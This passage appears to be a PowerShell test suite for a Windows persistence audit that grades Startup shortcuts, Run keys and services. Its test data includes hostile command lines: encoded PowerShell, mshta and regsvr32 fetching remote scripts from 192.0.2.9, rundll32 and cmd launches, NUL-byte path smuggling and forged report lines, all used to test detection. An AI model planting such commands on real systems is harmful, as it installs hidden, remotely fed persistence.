        foreach ($tg in @('C:\Program Files\Vendor\signed.msi', 'C:\Program Files\Vendor\signed.dll', 'C:\Program Files\Vendor\notes.pdf')) {
            $stR = StLnk $tg
            T "Startup: a shortcut to $tg (not a program) is a WARNING that says it opens through its file association" ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'which is not a program: Windows opens it through its file association') ([string]$stR.Lines[0])
        }
        # A %variable% Windows does not set for every account.
        $stR = StItem @{ Name = 'v.lnk'; Kind = 'lnk'; Target = 'C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe'; Args = '%DZ_PROBE_SW%'; Path = 'C:\x\v.lnk' } 'common'
        T 'Startup: a shortcut handed a %variable% Windows does not set for every account is read by hand' ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'names %dz_probe_sw%, which is not a variable Windows sets') ([string]$stR.Lines[0])
        # The working folder and the icon.
        $stR = StItem @{ Name = 'w.lnk'; Kind = 'lnk'; Target = $edgeT; Args = '--no-startup-window'; WorkDir = 'C:\Users\Public\x'; Path = 'C:\x\w.lnk' }
        T 'Startup: a shortcut whose working folder is a staging folder is CRITICAL' ($stR.Sev -eq 'CRITICAL' -and [string]$stR.Lines[0] -cmatch 'in a staging folder \(C:\\Users\\Public\\x\)') ([string]$stR.Lines[0])
        $stR = StItem @{ Name = 'w.lnk'; Kind = 'lnk'; Target = $edgeT; Args = '--no-startup-window'; WorkDir = 'C:\ProgramData\Acme'; Path = 'C:\x\w.lnk' }
        T 'Startup: a shortcut whose working folder a standard user may write to is a WARNING' ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'a folder a standard user may be able to write to: a program loads files from its working folder') ([string]$stR.Lines[0])
        $stR = StItem @{ Name = 'w.lnk'; Kind = 'lnk'; Target = $edgeT; Args = '--no-startup-window'; WorkDir = 'C:\Program Files (x86)\Microsoft\Edge\Application'; Path = 'C:\x\w.lnk' }
        T 'Startup: a shortcut whose working folder is its own program folder stays listed [INFO]' ($stR.Sev -eq 'OK' -and [string]$stR.Lines[0] -cmatch '^\[INFO\] ') ([string]$stR.Lines[0])
        $stR = StItem @{ Name = 'w.lnk'; Kind = 'lnk'; Target = 'C:\Users\me\AppData\Roaming\Spotify\Spotify.exe'; Args = '/minimized'; WorkDir = 'C:\Users\me\AppData\Roaming\Spotify'; Path = 'C:\x\w.lnk' }
        T 'Startup: in this account''s own folder, a working folder in its own AppData stays listed [INFO]' ($stR.Sev -eq 'OK') ([string]$stR.Lines[0])
        $stR = StItem @{ Name = 'i.lnk'; Kind = 'lnk'; Target = $edgeT; Args = '--no-startup-window'; Icon = '\\server\share\x.ico,0'; Path = 'C:\x\i.lnk' }
        T 'Startup: a shortcut that takes its icon from a network path is a WARNING' ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'takes its icon from a network path') ([string]$stR.Lines[0])
        # A relocated Startup folder is named, and a program kept inside the
        # folder being read is never "own AppData".
        $stR = StItem @{ Name = 'a.lnk'; Kind = 'lnk'; Target = $edgeT; Args = '--no-startup-window'; Path = 'C:\x\a.lnk' } 'user' 'C:\Users\me\AppData\Local\Relocated'
        T 'Startup: a Startup folder Windows has been told to keep somewhere else is a WARNING that names the value' ($stR.Sev -eq 'WARNING' -and @($stR.Lines | Where-Object { $_ -cmatch '^\[WARNING\] Startup folder for this account is set to C:\\Users\\me\\AppData\\Local\\Relocated \(Explorer\\User Shell Folders\)' }).Count -eq 1) (@($stR.Lines) -join ' | ')
        foreach ($dv in @(@('user', '%USERPROFILE%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup'), @('common', '%ProgramData%\Microsoft\Windows\Start Menu\Programs\Startup'))) {
            $stR = StItem @{ Name = 'a.lnk'; Kind = 'lnk'; Target = $edgeT; Args = '--no-startup-window'; Path = 'C:\x\a.lnk' } $dv[0] $dv[1]
            T "Startup: the default User Shell Folders value for the $($dv[0]) folder is not named" ($stR.Sev -eq 'OK') (@($stR.Lines) -join ' | ')
        }
        Add-File 'C:\Users\me\AppData\Local\Relocated\app.exe' 'vendor'
        $stR = StItem @{ Name = 'r.lnk'; Kind = 'lnk'; Target = 'C:\Users\me\AppData\Local\Relocated\app.exe'; Args = '/s'; Path = 'C:\Users\me\AppData\Local\Relocated\r.lnk' } 'user' '' 'C:\Users\me\AppData\Local\Relocated'
        T 'Startup: a shortcut to a program kept inside the (relocated) Startup folder itself is a WARNING, not own AppData' ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'a program kept inside the Startup folder itself') ([string]$stR.Lines[0])
        # ---- the re-review of the Startup part (2026-12-12) ----
        # A document is never signed: it still reads as opened through its
        # file association, not as an unsigned program.
        Add-File 'C:\Users\me\Documents\todo.txt' 'data'
        Add-File 'C:\Users\me\Documents\plan.docx' 'unsigned'
        foreach ($tg in 'C:\Users\me\Documents\todo.txt', 'C:\Users\me\Documents\plan.docx') {
            $stR = StLnk $tg
            T "Startup: a shortcut to an unsigned document ($tg) says it opens through its file association" ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'which is not a program: Windows opens it through its file association') ([string]$stR.Lines[0])
        }
        # A CRITICAL stands: an unset %variable%, or a program kept in the
        # folder, cannot lower it -- as a shortcut or as a Run value.
        $encA = '-enc ' + ('A' * 28)
        $stR = StLnk 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' ($encA + ' %Z%')
        T 'Startup: encoded PowerShell with an unset %variable% added is still CRITICAL' ($stR.Sev -eq 'CRITICAL') ([string]$stR.Lines[0])
        $stR = StLnk 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' '-File C:\Users\Public\x.ps1 %Z%'
        T 'Startup: a script in C:\Users\Public with an unset %variable% added is still CRITICAL' ($stR.Sev -eq 'CRITICAL') ([string]$stR.Lines[0])
        Add-File ($stUser + '\powershell.exe') 'ms'
        $stR = StLnk ($stUser + '\powershell.exe') $encA
        T 'Startup: encoded PowerShell from a program kept inside the Startup folder is still CRITICAL' ($stR.Sev -eq 'CRITICAL') ([string]$stR.Lines[0])
        Add-File 'C:\Users\Public\st\p.exe' 'vendor'
        $stR = StItem @{ Name = 'p.lnk'; Kind = 'lnk'; Target = 'C:\Users\Public\st\p.exe'; Args = ''; Path = 'C:\Users\Public\st\p.lnk' } 'user' '' 'C:\Users\Public\st'
        T 'Startup: a program in a staging folder is CRITICAL even when the Startup folder is that folder' ($stR.Sev -eq 'CRITICAL') ([string]$stR.Lines[0])
        foreach ($kd in 'ExpandString', 'String') {
            $rr = RunOne 'powershell.exe -w hidden -enc ZQBjAGgAbwA= %Z%' 'HKCU' $kd
            T "Run: encoded PowerShell with an unset %variable% added is still CRITICAL ($kd)" ($rr.Sev -eq 'CRITICAL') ([string]$rr.Lines[0])
        }
        # The working folder as Windows reads it.
        foreach ($c in @(@('"C:\Program Files (x86)\Microsoft\Edge\Application"', 'OK'), @('%ProgramFiles(x86)%\Microsoft\Edge\Application', 'OK'),
                         @('%PUBLIC%', 'CRITICAL'), @('C:\ProgramData', 'WARNING'), @('C:\Tools', 'WARNING'), @('%LOGONSERVER%\share', 'WARNING'))) {
            $stR = StItem @{ Name = 'w.lnk'; Kind = 'lnk'; Target = $edgeT; Args = '--no-startup-window'; WorkDir = $c[0]; Path = 'C:\x\w.lnk' }
            T "Startup: an Edge shortcut started in '$($c[0])' reads $($c[1])" ($stR.Sev -ceq $c[1]) ([string]$stR.Lines[0])
        }
        foreach ($icv in '"\\server\x.ico",0', '%LOGONSERVER%\x.ico,0') {
            $stR = StItem @{ Name = 'i.lnk'; Kind = 'lnk'; Target = $edgeT; Args = '--no-startup-window'; Icon = $icv; Path = 'C:\x\i.lnk' }
            T "Startup: a shortcut whose icon is '$icv' (a network path) is a WARNING" ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'takes its icon from a network path') ([string]$stR.Lines[0])
        }
        # The default folder, written out in full or with a trailing
        # backslash, is still the default.
        foreach ($dv in @(@('user', 'C:\Users\me\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup'), @('user', '%USERPROFILE%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\'), @('common', 'C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp'))) {
            $stR = StItem @{ Name = 'a.lnk'; Kind = 'lnk'; Target = $edgeT; Args = '--no-startup-window'; Path = 'C:\x\a.lnk' } $dv[0] $dv[1]
            T "Startup: the $($dv[0]) folder's default location spelled '$($dv[1])' is not named" ($stR.Sev -eq 'OK') (@($stR.Lines) -join ' | ')
        }
        # The association wording replaces only a plain verdict on a file
        # that is there: a more specific line is kept.
        $stR = StLnk 'C:\ProgramData\Acme\gone.dat'
        T 'Startup: a shortcut to a missing file where a standard user may write keeps the "not on disk ... a file placed there later runs" line' ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'which is not on disk, in a folder a standard user may be able to write to') ([string]$stR.Lines[0])
        $stR = StLnk 'Z:\share\doc.pdf'
        T 'Startup: a shortcut to a document on a mapped drive keeps the "not a plain file on a local fixed drive" line' ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'not a plain file on a local fixed drive') ([string]$stR.Lines[0])
        # An installer's advertised shortcut.
        $stR = StLnk 'C:\Windows\Installer\{90160000-0011-0000-0000-0000000FF1CE}\xlicons.exe'
        T 'Startup: an installer''s advertised shortcut is a WARNING that says so' ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch "is an installer's advertised shortcut") ([string]$stR.Lines[0])

        $rr = RunRep @() 'HKCU' $false 'unreadable' $true
        T 'Run: a key that answered with an error is a raised gap, never skipped as absent' ($rr.Gap -eq 'WARNING' -and @($rr.Lines).Count -eq 1) (@($rr.Lines) -join ' | ')

        # The measured table needs the place, the signer, the arguments and
        # the built-in name, each on its own (one weakened copy per rule).
        Add-File 'C:\Program Files\Acme\SecurityHealthSystray.exe' 'ms'
        $rr = RunOne '"C:\Program Files\Acme\SecurityHealthSystray.exe"' 'HKLM'
        T 'Run: the measured program''s name and signer at another place is not [OK]' ([string]$rr.Lines[0] -cnotmatch '^\[OK\]') ([string]$rr.Lines[0])
        Add-File 'C:\Windows\System32\SecurityHealthSystray.exe' 'mscorp'
        $rr = RunOne 'C:\Windows\system32\SecurityHealthSystray.exe' 'HKLM'
        T 'Run: the measured place and name signed under another Microsoft name is not [OK]' ([string]$rr.Lines[0] -cnotmatch '^\[OK\]') ([string]$rr.Lines[0])
        Add-File 'C:\Windows\System32\SecurityHealthSystray.exe' 'ms'
        $rr = RunOne 'SecurityHealthSystray.exe' 'HKLM'
        T 'Run: the measured program named without its folder is not [OK] (found by search, not by its place)' ([string]$rr.Lines[0] -cnotmatch '^\[OK\]') ([string]$rr.Lines[0])
        T 'Run: a profile folder too short to be one owns no AppData' (-not (Test-OwnAppData 'C:\AppData\Local\x.exe' (Get-AsciiFold 'C:\'))) ''

        # One of Microsoft's applications is listed only from outside the
        # Windows folder, only from an administrator's folder or this
        # account's own AppData, and only with plain switches.
        Add-File 'C:\Windows\Help\helper.exe' 'mscorp'
        $rr = RunOne 'C:\Windows\Help\helper.exe /s' 'HKLM'
        T 'Run: a Microsoft Corporation program inside the Windows folder that this check does not know is a WARNING' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])
        Add-File 'C:\Users\me\Desktop\ms.exe' 'mscorp'
        $rr = RunOne '"C:\Users\me\Desktop\ms.exe" /s' 'HKCU'
        T 'Run: a Microsoft Corporation program on the Desktop (a folder its user writes, not AppData) is a WARNING' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])
        $rr = RunOne '"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" C:\Users\me\x.html' 'HKCU'
        T 'Run: Edge handed a file is a WARNING, not a sign-in launch' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])
        $rr = RunOne '"C:\Users\me\AppData\Roaming\Spotify\Spotify.exe" /minimized' 'HKLM'
        T 'Run: another vendor''s program from one user''s AppData in HKLM is a WARNING' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])
        $rr = RunOne 'U' 'HKLM'
        T 'Run: an Active Setup argument-only form means nothing in a Run key and is a WARNING' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])

        # The report: a fault, a line break, and more values than any Windows keeps.
        $rr = Get-RunReport -Keys @(@{ Key = 'HKCU\x'; Hive = 'HKCU'; Once = $false; State = 'ok'; Values = @(@{ Name = 'a'; Raw = 'C:\Windows\system32\SecurityHealthSystray.exe'; Kind = 'String' }) }) -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot '' -SystemDrive '' -ProfileRoot 'C:\Users\me'
        T 'Run: a fault inside the check on one value is a WARNING on that value, never a clean line and never no line' ($rr.Sev -eq 'WARNING' -and @($rr.Lines).Count -eq 1 -and [string]$rr.Lines[0] -cmatch "^\[WARNING\] Run value 'a' in HKCU\\x could not be graded -- this check failed on it \(") (@($rr.Lines) -join ' | ')
        $rr = RunRep @(@{ Name = "n`r`n[OK] x"; Raw = "C:\ProgramData\Acme\evil.exe`n[OK] Run keys: 9 command(s) graded, none raised"; Kind = 'String' })
        T 'Run: a value name or command holding a line break cannot write a report line of its own' (@($rr.Lines | Where-Object { $_ -cmatch "[`r`n]" }).Count -eq 0 -and @($rr.Lines | Where-Object { $_ -cmatch '^\[OK\]' }).Count -eq 0 -and $rr.Sev -ne 'OK') (@($rr.Lines) -join ' | ')
        $lots = @(); foreach ($i in 1..515) { $lots += @{ Name = "v$i"; Raw = '"C:\Users\me\AppData\Roaming\Spotify\Spotify.exe" /minimized'; Kind = 'String' } }
        $rr = RunRep $lots
        T 'Run: more values than any Windows keeps are a raised gap for the rest, and no all-clear is said' ($rr.Gap -eq 'WARNING' -and @($rr.Lines | Where-Object { $_ -cmatch '^\[WARNING\] Run-key check NOT performed for 3 value\(s\)' }).Count -eq 1 -and @($rr.Lines | Where-Object { $_ -cmatch '^\[OK\] Run keys' }).Count -eq 0) ([string]$rr.Lines[-1])

        # ---- Services (-Part Service): the same judgement, the services' words ----
        $svcGroups = @{ 'netsvcs' = @('appinfo', 'dzpub', 'dzvend', 'dzmsnew', 'dzgone', 'dznodll'); 'localservice' = @('audioendpointbuilder', 'alg') }
        # The machine's environment, as the live reader builds it (names A-Z
        # folded); dzmachine is a variable only the machine defines.
        $svcEnv = @{ systemroot = 'C:\Windows'; windir = 'C:\Windows'; systemdrive = 'C:'; programfiles = 'C:\Program Files'; programw6432 = 'C:\Program Files'
                     'programfiles(x86)' = 'C:\Program Files (x86)'; programdata = 'C:\ProgramData'; allusersprofile = 'C:\ProgramData'; public = 'C:\Users\Public'
                     dzmachine = 'C:\ProgramData\dz'; path = '%SystemRoot%\system32;%SystemRoot%;%SystemRoot%\System32\Wbem;%SYSTEMROOT%\System32\WindowsPowerShell\v1.0\' }
        function SvcRep { param([object[]]$Svcs, [bool]$Elev = $true, [bool]$GroupsRead = $true)
            return (Get-ServiceReport -Services @($Svcs) -Groups $svcGroups -GroupsRead $GroupsRead -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot $SR -SystemDrive 'C:' -Elevated $Elev -MachineEnv $svcEnv)
        }
        function Svc { param([string]$Name, [string]$Image, [int]$Type = 16, [int]$Start = 2, [string]$Dll = '', [string]$Kind = 'ExpandString', [string]$DllKind = 'ExpandString', [string]$State = 'ok', [string]$TypeKind = 'DWord')
            # (No ServiceDll value at all unless a case names one.)
            if ($Dll.Length -eq 0 -and -not $PSBoundParameters.ContainsKey('DllKind')) { $DllKind = '' }
            return @{ Name = $Name; State = $State; Error = 'Access is denied.'; Type = $Type; TypeKind = $TypeKind; Start = $Start; Image = $Image; ImageKind = $Kind; Dll = $Dll; DllKind = $DllKind }
        }
        function SvcOne { param([string]$Name, [string]$Image, [int]$Start = 2, [string]$Dll = '', [int]$Type = 32, [string]$Kind = 'ExpandString')
            return (SvcRep @((Svc $Name $Image $Type $Start $Dll $Kind)))
        }
        Add-File 'C:\Windows\System32\spoolsv.exe' 'ms'
        Add-File 'C:\Windows\System32\svchost.exe' 'ms'
        Add-File 'C:\Windows\System32\appinfo.dll' 'ms'
        Add-File 'C:\Windows\System32\AudioEndpointBuilder.dll' 'ms' '' 'audioepb.dll.mui'
        Add-File 'C:\Windows\System32\alg.exe' 'ms' '' 'ALG.exe.mui'
        Add-File 'C:\Windows\System32\dznew.dll' 'ms'
        Add-File 'C:\Windows\System32\vendor.dll' 'vendor'
        Add-File 'C:\Windows\System32\cmd.exe' 'ms'
        Add-File 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' 'ms'
        Add-File 'C:\Windows\System32\mshta.exe' 'ms'
        Add-File 'C:\Windows\System32\rundll32.exe' 'ms'
        Add-File 'C:\Windows\System32\regsvr32.exe' 'ms'
        Add-File 'C:\ProgramData\dz\helper.exe' 'ms' '' 'Cmd.Exe'
        Add-File 'C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26100.4-0\MsMpEng.exe' 'ms' '' 'MsMpEng.exe'
        $script:disk[(Get-AsciiFold 'C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26100.4-0\MsMpEng.exe')].CN = 'Microsoft Windows Publisher'
        Add-File 'C:\Program Files (x86)\Google\GoogleUpdater\159.0.8140.0\updater.exe' 'google' '' 'updater.exe'
        Add-File 'C:\Program Files (x86)\Google\GoogleUpdater\beta\updater.exe' 'google' '' 'updater.exe'

        # Windows' own lines: [OK], each with its identity.
        $svr = SvcOne 'Spooler' '%SystemRoot%\System32\spoolsv.exe'
        T 'Service: Windows'' own spoolsv.exe at its place, signed and built as itself, is [OK]' ($svr.Sev -eq 'OK' -and [string]$svr.Lines[0] -cmatch "^\[OK\] Service 'Spooler': C:\\Windows\\System32\\spoolsv\.exe \(signed by Microsoft Windows\)") ([string]$svr.Lines[0])
        $svr = SvcOne 'ALG' '%SystemRoot%\System32\alg.exe'
        T 'Service: a Windows program whose built name carries .mui (measured: ALG.exe.mui) is still [OK]' ($svr.Sev -eq 'OK' -and [string]$svr.Lines[0] -cmatch '^\[OK\]') ([string]$svr.Lines[0])
        $svr = SvcOne 'Spooler' '\SystemRoot\System32\spoolsv.exe'
        T 'Service: an ImagePath in the NT form \SystemRoot\ (a driver''s form) is named, never rewritten into the Windows folder' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'in the form Windows uses for drivers') ([string]$svr.Lines[0])
        $svr = SvcOne 'Spooler' '\??\C:\Windows\System32\spoolsv.exe'
        T 'Service: an ImagePath in the NT form \??\ is named too' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'in the form Windows uses for drivers') ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'Appinfo' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 32 3 '%SystemRoot%\System32\appinfo.dll'))
        T 'Service: a shared-host service is graded by the DLL svchost loads -- a measured Windows DLL is [OK], naming the group' ($svr.Sev -eq 'OK' -and [string]$svr.Lines[0] -cmatch "^\[OK\] Service 'Appinfo': C:\\Windows\\System32\\appinfo\.dll \(signed by Microsoft Windows\), loaded by svchost\.exe -k netsvcs") ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'AudioEndpointBuilder' '%SystemRoot%\System32\svchost.exe -k LocalService -p -s AudioEndpointBuilder' 32 2 '%SystemRoot%\System32\AudioEndpointBuilder.dll'))
        T 'Service: a Windows DLL built under another name than its file (measured: AudioEndpointBuilder.dll as audioepb.dll) is [OK] by its row, and -s with the service''s own name is Windows'' form' ($svr.Sev -eq 'OK') ([string]$svr.Lines[0])
        $svr = SvcOne 'WinDefend' '"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26100.4-0\MsMpEng.exe"'
        T 'Service: Defender in its versioned platform folder is [OK] by its row (<ver> is one folder of digits)' ($svr.Sev -eq 'OK') ([string]$svr.Lines[0])
        Add-File 'C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26110.10-0\MsMpEng.exe' 'ms' '' 'MsMpEng.exe'
        $svr = SvcOne 'WinDefend' '"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26110.10-0\MsMpEng.exe"'
        T 'Service: Defender''s newer platform, signed "Microsoft Windows" (measured 2026-12-20), is [OK] too' ($svr.Sev -eq 'OK' -and [string]$svr.Lines[0] -cmatch '^\[OK\]') ([string]$svr.Lines[0])
        Add-File 'C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26110.10-0\NisSrv.exe' 'mscorp' '' 'NisSrv.exe'
        $svr = SvcOne 'WdNisSvc' '"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26110.10-0\NisSrv.exe"'
        T 'Service: a Defender platform program signed by a signer neither row holds is not [OK]' ($svr.Sev -ne 'OK' -or [string]$svr.Lines[0] -cnotmatch '^\[OK\]') ([string]$svr.Lines[0])
        $svr = SvcOne 'GoogleUpdaterService' '"C:\Program Files (x86)\Google\GoogleUpdater\159.0.8140.0\updater.exe" --system --windows-service --service=update'
        T 'Service: a vendor''s measured line (Google''s updater, a value among its switches) is listed, never [OK]' ($svr.Sev -eq 'OK' -and [string]$svr.Lines[0] -cmatch '^\[INFO\] .*a line measured on a clean Windows for this program: listed, not cleared') ([string]$svr.Lines[0])
        $svr = SvcOne 'GoogleUpdaterService' '"C:\Program Files (x86)\Google\GoogleUpdater\beta\updater.exe" --system --windows-service --service=update'
        T 'Service: the same program where <ver> would be a word, not a version, is not the row: its valued switch is a WARNING' ($svr.Sev -eq 'WARNING') ([string]$svr.Lines[0])
        T 'Service: <ver> is one folder of digits joined by . _ or -, never two folders and never empty' ((Test-KnownRowPath 'C:\X\1.2.3-4\a.exe' '\X\<ver>\a.exe' 'C:\Windows' 'C:') -and (Test-KnownRowPath 'C:\X\GuestAgent_2.7.41491.1243_2026-12-13_210341\a.exe' '\X\GuestAgent_<ver>\a.exe' 'C:\Windows' 'C:') -and -not (Test-KnownRowPath 'C:\X\1\2\a.exe' '\X\<ver>\a.exe' 'C:\Windows' 'C:') -and -not (Test-KnownRowPath 'C:\X\\a.exe' '\X\<ver>\a.exe' 'C:\Windows' 'C:') -and -not (Test-KnownRowPath 'C:\X\1.x\a.exe' '\X\<ver>\a.exe' 'C:\Windows' 'C:') -and (Test-KnownRowPath 'C:\Windows\System32\a.exe' 'System32\a.exe' 'C:\Windows' 'C:')) ''

        # Every hostile shape is named, whatever signed the program.
        foreach ($hc in @(
            @('cmd /c', '%SystemRoot%\System32\cmd.exe /c C:\ProgramData\dz\x.ps1'),
            @('powershell -enc', '%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe -enc SQBFAFgA'),
            @('mshta and an address', '%SystemRoot%\System32\mshta.exe http://192.0.2.9/a.hta'),
            @('rundll32 and an entry point', '%SystemRoot%\System32\rundll32.exe C:\ProgramData\dz\x.dll,Start'),
            @('regsvr32 /i: and an address', '%SystemRoot%\System32\regsvr32.exe /s /n /u /i:http://192.0.2.9/x.sct scrobj.dll'),
            @('cmd under another name', 'C:\ProgramData\dz\helper.exe /c whoami'),
            @('an unsigned program', 'C:\ProgramData\dz\agent.exe'),
            @('a staging folder written with a dot', 'C:\Users\.\Public\svc.exe'),
            @('svchost handed anything else', '%SystemRoot%\System32\svchost.exe -k netsvcs -x'))) {
            $svr = SvcOne 'dzhost' $hc[1]
            T "Service: $($hc[0]) as a service is raised, never [OK] or [INFO]" ($svr.Sev -ne 'OK' -and [string]$svr.Lines[0] -cmatch '^\[(WARNING|CRITICAL)\]') ([string]$svr.Lines[0])
        }
        $o0 = $script:opened.Count
        $svr = SvcOne 'dzunc' '\\192.0.2.9\share\svc.exe'
        $oNew = @($script:opened | Select-Object -Skip $o0)
        T 'Service: a program on a share is named and NEVER opened (opening it would make this audit connect there)' ($svr.Sev -ne 'OK' -and @($oNew | Where-Object { (Get-AsciiFold ([string]$_)) -cmatch '192\.0\.2\.9' }).Count -eq 0) (([string]$svr.Lines[0]) + ' | opened: ' + ($oNew -join ', '))
        $svr = SvcOne 'dzoff' '%SystemRoot%\System32\cmd.exe /c C:\ProgramData\dz\x.ps1' 4
        T 'Service: a disabled hostile service is still raised, and the line says it is disabled' ($svr.Sev -ne 'OK' -and [string]$svr.Lines[0] -cmatch 'disabled now') ([string]$svr.Lines[0])
        $svr = SvcOne 'dzsz' '%ProgramData%\dz\agent.exe' 2 '' 32 'String'
        T 'Service: a plain-text ImagePath (REG_SZ) holding a %variable% is a WARNING: what it starts is not something this check can tell' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'plain-text value \(REG_SZ\)') ([string]$svr.Lines[0])

        # Windows' shared host: the DLL decides, and so do the group rules.
        $svr = SvcRep @((Svc 'dzpub' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 32 2 'C:\Users\Public\dz.dll'))
        T 'Service: svchost loading a DLL from a staging path is CRITICAL' ($svr.Sev -eq 'CRITICAL') ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'dzpub' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 32 2 ('C:\Users\Public\dz.dll' + [string][char]0 + '%SystemRoot%\System32\appinfo.dll')))
        T 'Service DLL: the host loads the DLL before a NUL (a staging one) -- CRITICAL, and Windows'' own DLL hidden after it is named' ($svr.Sev -eq 'CRITICAL' -and [string]$svr.Lines[0] -cmatch "^\[CRITICAL\] Service 'dzpub' ServiceDll holds a NUL character.*appinfo\.dll.*What Windows reads: ") ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'appinfo' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 32 2 ('%SystemRoot%\System32\appinfo.dll' + [string][char]0)))
        T 'Service DLL: Windows'' own ServiceDll with one extra NUL at its end reads as itself' ($svr.Sev -eq 'OK' -and [string]$svr.Lines[0] -cnotmatch 'NUL') ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'dzpub' ('%SystemRoot%\system32\svchost.exe' + [string][char]0 + 'C:\Windows\System32\spoolsv.exe') 32 2 'C:\Users\Public\dz.dll'))
        T 'Service: a NUL after svchost''s own line cannot keep its DLL from being graded -- a staging DLL is CRITICAL' ($svr.Sev -eq 'CRITICAL' -and (@($svr.Lines) -join ' ') -cmatch 'holds a NUL character' -and (@($svr.Lines) -join ' ') -cmatch 'Users\\Public\\dz\.dll') (@($svr.Lines) -join ' | ')
        $svr = SvcOne 'dznulimg' ('C:\Users\Public\dz.exe' + [string][char]0 + '%SystemRoot%\System32\spoolsv.exe') 2 '' 16
        T 'Service: the service manager starts the program before a NUL in ImagePath -- CRITICAL, and what is hidden is named' ($svr.Sev -eq 'CRITICAL' -and [string]$svr.Lines[0] -cmatch "^\[CRITICAL\] Service 'dznulimg' holds a NUL character.*spoolsv\.exe.*What Windows reads: ") ([string]$svr.Lines[0])
        $svr = SvcOne 'dznulpct' ('C:\Users\Public\dz.exe' + [string][char]0 + '%x%') 2 '' 16 'String'
        T 'Service: a % hidden after a NUL in a REG_SZ ImagePath cannot lower the staging program before it' ($svr.Sev -eq 'CRITICAL' -and [string]$svr.Lines[0] -cmatch 'holds a NUL character') ([string]$svr.Lines[0])
        $svr = SvcOne 'dznulunk' ('C:\Users\Public\dz.exe' + [string][char]0 + '%DZNOPE%\x.exe') 2 '' 16
        T 'Service: an undefined variable hidden after a NUL cannot lower the staging program before it' ($svr.Sev -eq 'CRITICAL') ([string]$svr.Lines[0])
        $svr = SvcOne 'dznulleft' ('C:\Users\Public\dz.exe' + [string][char]0 + ' 50%') 2 '' 16
        T 'Service: a lone % hidden after a NUL cannot lower the staging program before it' ($svr.Sev -eq 'CRITICAL') ([string]$svr.Lines[0])
        $svr = SvcOne 'dznulonly' ([string][char]0 + [string][char]0) 2 '' 16
        T 'Service: an ImagePath of only NULs names no program, and says so (never "could not be graded")' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'names no program' -and [string]$svr.Lines[0] -cnotmatch 'could not be graded') ([string]$svr.Lines[0])
        T 'Service: a ServiceDll that differs only by a trailing NUL is the same DLL' (Test-SameDll ('%SystemRoot%\System32\appinfo.dll' + [string][char]0) 'ExpandString' 'C:\Windows\System32\appinfo.dll' 'String' $svcEnv) ''
        T 'Service: a ServiceDll with text hidden after a NUL is never the same DLL as one without' (-not (Test-SameDll ('%SystemRoot%\System32\appinfo.dll' + [string][char]0 + 'C:\Users\Public\e.dll') 'ExpandString' 'C:\Windows\System32\appinfo.dll' 'String' $svcEnv)) ''
        $svr = SvcRep @(@{ Name = 'Appinfo'; State = 'ok'; Error = ''; Type = 32; TypeKind = 'DWord'; Start = 3; Image = '%SystemRoot%\system32\svchost.exe -k netsvcs -p'; ImageKind = 'ExpandString'; Dll = '%SystemRoot%\System32\appinfo.dll'; DllKind = 'ExpandString'; DllKey = ('%SystemRoot%\System32\appinfo.dll' + [string][char]0 + 'C:\Users\Public\e.dll'); DllKeyKind = 'ExpandString' })
        T 'Service: a second ServiceDll that hides text after a NUL is read and said -- never [OK]' ($svr.Sev -ne 'OK' -and (@($svr.Lines) -join ' ') -cmatch 'holds a NUL character') (@($svr.Lines) -join ' | ')
        $svr = SvcRep @((Svc 'dzvend' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 32 2 '%SystemRoot%\System32\vendor.dll'))
        T 'Service: svchost loading another vendor''s DLL, even from System32, is a WARNING' ($svr.Sev -eq 'WARNING' -and [string]$svr.Lines[0] -cmatch 'that host loads Windows'' own service DLLs') ([string]$svr.Lines[0])
        $svr = SvcRep @((Svc 'dzmsnew' '%SystemRoot%\system32\svchost.exe -k netsvcs -p' 32 2 '%SystemRoot%\System32\dznew.dll'))
